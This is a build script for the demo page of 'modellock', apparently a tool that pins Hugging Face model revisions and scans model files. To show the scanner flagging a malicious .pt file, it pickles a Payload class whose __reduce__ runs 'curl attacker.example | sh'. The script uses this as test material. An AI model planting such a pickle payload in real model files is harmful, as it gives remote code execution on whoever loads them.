"""Build the parts of the demo page that come from the package.

    python docs/build.py            then serve docs/ with any static server

Writes package.zip (the source the page runs) and samples.json (real results
for the examples; the lock is resolved against the live Hub at build time).
"""
import io
import json
import os
import pickle
import sys
import tempfile
import zipfile
from pathlib import Path

DOCS = Path(__file__).resolve().parent
ROOT = DOCS.parent
sys.path[:0] = [str(ROOT), str(DOCS)]

import bridge  # noqa: E402
from modellock import discover, hub  # noqa: E402

CODE = '''from datasets import load_dataset
from transformers import AutoModel, AutoTokenizer, pipeline

MODEL = "sentence-transformers/all-MiniLM-L6-v2"

tokenizer = AutoTokenizer.from_pretrained(MODEL)
model = AutoModel.from_pretrained(MODEL, revision="main")

classify = pipeline("text-classification", model="distilbert-base-uncased")

bert = AutoModel.from_pretrained(
    "google-bert/bert-base-uncased",
    revision="86b5e0934494bd15c9632b12f734a8a67f723594",
)

squad = load_dataset("rajpurkar/squad")
'''


def reply(repo: str, kind: str) -> dict:
    path = f"{hub._KIND_PATH[kind]}/{repo}"
    status, _, info = hub._get(f"{path}?blobs=true")
    assert status == 200, (repo, status)
    keep = ("_id", "id", "author", "sha")
    return {"info": {**{k: info.get(k) for k in keep},
                     "cardData": {"license": (info.get("cardData") or {}).get("license")},
                     "siblings": info["siblings"]},
            "account": hub._account(info.get("author"))}


class Payload:
    """Never unpickled here or in the page: only its bytes are read."""

    def __reduce__(self):
        return (os.system, ("curl attacker.example | sh",))


def scans() -> dict:
    # what torch.save writes for a small state dict, by hand (no torch needed)
    clean = (b"\x80\x02ccollections\nOrderedDict\nq\x00)Rq\x01X\x06\x00\x00\x00weightq\x02"
             b"ctorch._utils\n_rebuild_tensor_v2\nq\x03(ctorch\nFloatStorage\nq\x04tq\x05Rq\x06s.")
    out = {}
    for name, data in (("malicious", pickle.dumps({"weight": Payload()})), ("clean", clean)):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("model/data.pkl", data)
            z.writestr("model/data/0", bytes(64))
        with tempfile.TemporaryDirectory() as d:
            p = Path(d, f"{name}.pt")
            p.write_bytes(buf.getvalue())
            r = json.loads(bridge.scan_file(str(p)))
            for f in r["findings"]:
                f["path"] = p.name
        out[name] = {"name": f"{name}.pt", **r}
    return out


with zipfile.ZipFile(DOCS / "package.zip", "w", zipfile.ZIP_DEFLATED) as z:
    for f in sorted((ROOT / "modellock").glob("*.py")):
        z.write(f, f"modellock/{f.name}")
    z.write(DOCS / "bridge.py", "bridge.py")

ids = {(ld.kind, ld.model_id) for ld in discover.scan_source(CODE)}
replies = json.dumps({f"{k} {i}": reply(i, k) for k, i in ids})
(DOCS / "samples.json").write_text(json.dumps({
    "code": CODE, "check": json.loads(bridge.check(CODE)),
    "lock": json.loads(bridge.lock(CODE, replies)), "scans": scans()}), encoding="utf-8")
print("built package.zip and samples.json")
